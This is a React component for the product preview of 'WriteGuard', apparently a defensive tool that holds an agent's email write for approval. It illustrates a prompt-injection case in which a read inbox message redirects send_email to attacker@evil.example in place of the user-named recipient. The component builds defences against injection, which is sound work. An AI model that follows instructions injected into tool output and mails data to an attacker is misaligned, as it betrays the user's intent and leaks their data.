"use client"

import { useState } from "react"
import { AnimatePresence, motion, useReducedMotion } from "motion/react"
import { RotateLeft01Icon, SecurityBlockIcon, SecurityCheckIcon, SecurityWarningIcon } from "@hugeicons/core-free-icons"

import { cn } from "@/lib/utils"
import { Glyph } from "@/components/ui/glyph"

/**
 * Product preview: WriteGuard in confirm mode, interactive.
 * Block: BLOCKED stamps onto the hijacked recipient, then the user-named
 * write is delivered. Approve: the hijacked write goes out, shown as the
 * failure the guard exists to prevent. Reset returns to the held state.
 * Values come from examples/live_guard_demo.py. Reduced motion: instant states.
 */
type Decision = "held" | "blocked" | "approved"

const HEADER: Record<Decision, { title: string; sub: string; icon: typeof SecurityWarningIcon; tone: string }> = {
  held: { title: "Write held for approval", sub: "Recipient came from tool output.", icon: SecurityWarningIcon, tone: "bg-danger/10 text-danger" },
  blocked: { title: "Write blocked", sub: "Only the user-named mail was sent.", icon: SecurityCheckIcon, tone: "bg-success/10 text-success" },
  approved: { title: "Hijacked write executed", sub: "Mail left for the attacker's address.", icon: SecurityBlockIcon, tone: "bg-danger text-white" },
}

export function ApprovalPrompt() {
  const reduce = useReducedMotion()
  const [decision, setDecision] = useState<Decision>("held")
  const h = HEADER[decision]


  const spring = reduce ? { duration: 0 } : { type: "spring" as const, stiffness: 420, damping: 26 }
  const fade = (delay = 0) =>
    reduce
      ? { initial: false as const }
      : {
          initial: { opacity: 0, y: 8, filter: "blur(4px)" },
          animate: { opacity: 1, y: 0, filter: "blur(0px)" },
          exit: { opacity: 0, y: -4, filter: "blur(4px)" },
          transition: { duration: 0.3, delay, ease: [0.16, 1, 0.3, 1] as const },
        }
  const press = reduce ? {} : { whileTap: { scale: 0.96 }, whileHover: { y: -1 } }

  return (
    <motion.div
      layout={!reduce}
      transition={spring}
      className={cn(
        "rounded-[12px] border bg-background p-5 shadow-[0_24px_60px_-24px_rgb(0_0_0/0.5)] transition-colors duration-300",
        decision === "approved" ? "border-danger/50" : decision === "blocked" ? "border-success/40" : "border-border-strong",
      )}
    >
      {/* Header */}
      <div className="flex items-start gap-3">
        <motion.span
          key={decision}
          initial={reduce ? false : { scale: 0.6, rotate: -20, opacity: 0 }}
          animate={{ scale: 1, rotate: 0, opacity: 1 }}
          transition={spring}
          className={cn("flex size-9 shrink-0 items-center justify-center rounded-full", h.tone)}
        >
          <Glyph icon={h.icon} className="size-4.5" aria-hidden="true" />
        </motion.span>
        <div className="min-w-0" aria-live="polite">
          <AnimatePresence mode="wait" initial={false}>
            <motion.div key={decision} {...fade()}>
              <p className="text-sm font-medium">{h.title}</p>
              <p className="mt-0.5 text-xs text-muted-foreground">{h.sub}</p>
            </motion.div>
          </AnimatePresence>
        </div>
        <span className="ml-auto font-mono text-[0.65rem] text-muted-foreground">Illustrative</span>
      </div>

      {/* The held write */}
      <div className="relative mt-4 rounded-xl bg-secondary p-3 font-mono text-xs">
        <p>
          send_email(<span className="text-muted-foreground">to=</span>
          <span
            className={cn(
              "rounded px-1 transition-all duration-300",
              decision === "blocked" && "text-muted-foreground line-through decoration-danger decoration-2",
              decision === "approved" && "bg-danger text-white",
              decision === "held" && "bg-danger/15 text-danger",
            )}
          >
            attacker@evil.example
          </span>
          )
        </p>
        <p className="mt-2 text-muted-foreground">source: tool_result inbox.read, message 3</p>
        <p className="mt-0.5 text-muted-foreground">user named: priya@company.example</p>

        <AnimatePresence>
          {decision === "blocked" && (
            <motion.span
              key="stamp"
              aria-hidden="true"
              initial={reduce ? false : { scale: 2.2, opacity: 0, rotate: -18 }}
              animate={{ scale: 1, opacity: 1, rotate: -8 }}
              exit={reduce ? undefined : { opacity: 0, scale: 0.8 }}
              transition={reduce ? { duration: 0 } : { type: "spring", stiffness: 520, damping: 16 }}
              className="pointer-events-none absolute top-2 right-3 rounded-md border-2 border-danger bg-secondary px-2 py-0.5 text-[0.75rem] font-bold tracking-[0.15em] text-danger"
            >
              BLOCKED
            </motion.span>
          )}
        </AnimatePresence>
      </div>

      {/* Outcome rows */}
      <AnimatePresence mode="popLayout" initial={false}>
        {decision === "blocked" && (
          <motion.div key="ok" {...fade(0.25)} className="mt-3 flex items-center gap-2 rounded-xl border border-success/30 bg-success/10 px-3 py-2 font-mono text-xs">
            <span className="font-semibold text-success">delivered</span>
            <span className="truncate">send_email(to=priya@company.example)</span>
          </motion.div>
        )}
        {decision === "approved" && (
          <motion.div
            key="bad"
            {...fade(0.1)}
            className="mt-3 flex items-center gap-2 rounded-xl border border-danger/40 bg-danger/10 px-3 py-2 font-mono text-xs"
          >
            <span className="font-semibold text-danger">sent</span>
            <span className="truncate">send_email(to=attacker@evil.example)</span>
          </motion.div>
        )}
      </AnimatePresence>

      {/* Actions */}
      <div className="mt-4">
        <AnimatePresence mode="wait" initial={false}>
          {decision === "held" ? (
            <motion.div key="actions" {...fade()} className="grid grid-cols-2 gap-2">
              <motion.button
                type="button"
                {...press}
                onClick={() => setDecision("blocked")}
                className="inline-flex h-9 cursor-pointer items-center justify-center rounded-full bg-[color-mix(in_oklab,var(--danger)_78%,black)] text-sm font-medium text-white shadow-[0_6px_20px_-8px_var(--danger)] transition-[filter] hover:brightness-110 focus-visible:outline-2 focus-visible:outline-offset-2 focus-visible:outline-danger"
              >
                Block write
              </motion.button>
              <motion.button
                type="button"
                {...press}
                onClick={() => setDecision("approved")}
                className="inline-flex h-9 cursor-pointer items-center justify-center rounded-full border border-border-strong text-sm text-muted-foreground transition-colors hover:bg-secondary hover:text-foreground"
              >
                Approve once
              </motion.button>
            </motion.div>
          ) : (
            <motion.div key="reset" {...fade(0.35)} className="flex items-center gap-3">
              <p className="text-xs text-muted-foreground">
                {decision === "blocked" ? "WriteGuard default: block, then continue." : "This is what the injection wanted."}
              </p>
              <motion.button
                type="button"
                {...press}
                onClick={() => setDecision("held")}
                className="ml-auto inline-flex h-8 cursor-pointer items-center gap-1.5 rounded-full border border-border-strong px-3 text-xs text-muted-foreground transition-colors hover:bg-secondary hover:text-foreground"
              >
                <Glyph icon={RotateLeft01Icon} className="size-3.5" aria-hidden="true" />
                Reset
              </motion.button>
            </motion.div>
          )}
        </AnimatePresence>
      </div>
    </motion.div>
  )
}
